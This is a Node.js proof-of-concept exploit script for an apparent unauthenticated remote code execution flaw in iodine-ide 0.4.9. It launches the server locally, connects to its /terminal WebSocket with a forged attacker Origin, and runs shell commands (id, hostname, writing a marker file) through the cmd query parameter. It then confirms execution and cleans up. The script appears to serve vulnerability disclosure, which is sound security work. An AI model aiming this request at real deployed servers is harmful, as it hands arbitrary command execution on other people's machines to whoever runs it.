import { spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { request } from "node:http";
import { createRequire } from "node:module";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.IODINE_PACKAGE_DIR;
if (!packageDir || !existsSync(join(packageDir, "server/dist/index.js"))) {
  console.error("Set IODINE_PACKAGE_DIR to an install containing iodine-ide@0.4.9");
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(join(packageDir, "package.json"), "utf8")).version;
if (installedVersion !== "0.4.9") {
  console.error(`Expected iodine-ide@0.4.9, found ${installedVersion}`);
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.IODINE_PORT ?? 33227);
const lab = mkdtempSync(join(tmpdir(), "iodine-ide-repro-"));
const home = join(lab, "home");
mkdirSync(home, { recursive: true });
const marker = join(lab, "rce-proof.txt");
const WebSocket = createRequire(join(packageDir, "server/dist/index.js"))("ws");

const child = spawn(process.execPath, [join(packageDir, "server/dist/index.js")], {
  cwd: lab,
  env: {
    ...process.env,
    HOME: home,
    PORT: String(port),
    NODE_ENV: "production",
  },
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
child.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
child.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

const getHealth = () =>
  new Promise((resolveRequest, rejectRequest) => {
    const req = request(
      { host: hostAddress, port, path: "/api/health", method: "GET" },
      (response) => {
        let body = "";
        response.on("data", (chunk) => {
          body += chunk;
        });
        response.on("end", () => resolveRequest({ status: response.statusCode, body }));
      },
    );
    req.on("error", rejectRequest);
    req.end();
  });

const runTerminal = (command) =>
  new Promise((resolveTerminal, rejectTerminal) => {
    const url = `ws://${hostAddress}:${port}/terminal?cmd=${encodeURIComponent(command)}`;
    const socket = new WebSocket(url, { origin: "http://attacker.invalid" });
    const messages = [];
    socket.on("open", () => {
      console.log(`websocketOpen=${url}`);
    });
    socket.on("message", (data) => {
      const parsed = JSON.parse(data.toString());
      messages.push(parsed);
      if (parsed.type === "output") {
        console.log(`messageOutput=${JSON.stringify(parsed.data)}`);
      } else {
        console.log(`message=${JSON.stringify(parsed)}`);
      }
    });
    socket.on("error", rejectTerminal);
    socket.on("close", () => resolveTerminal(messages));
  });

try {
  const deadline = Date.now() + 20000;
  let health = null;
  while (Date.now() < deadline) {
    try {
      const response = await getHealth();
      if (response.status === 200) {
        health = response;
        break;
      }
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 200));
  }
  if (!health) throw new Error(`iodine-ide server did not start: ${serverOutput}`);
  console.log(`iodine-ide=${installedVersion} listener=http://${hostAddress}:${port}`);
  console.log(`healthStatus=${health.status} body=${health.body}`);
  console.log("=== unauthenticated WebSocket terminal with attacker Origin ===");
  await runTerminal(`id; hostname; echo REMOTE_WRITE_BY_WS > ${marker}`);
  await new Promise((resolveWait) => setTimeout(resolveWait, 300));
  console.log(`markerExists=${existsSync(marker)}`);
  console.log(
    `markerContent=${JSON.stringify(existsSync(marker) ? readFileSync(marker, "utf8") : "")}`,
  );
} finally {
  child.kill("SIGTERM");
  await new Promise((resolveExit) => {
    const timer = setTimeout(() => {
      child.kill("SIGKILL");
      resolveExit();
    }, 3000);
    child.once("exit", () => {
      clearTimeout(timer);
      resolveExit();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
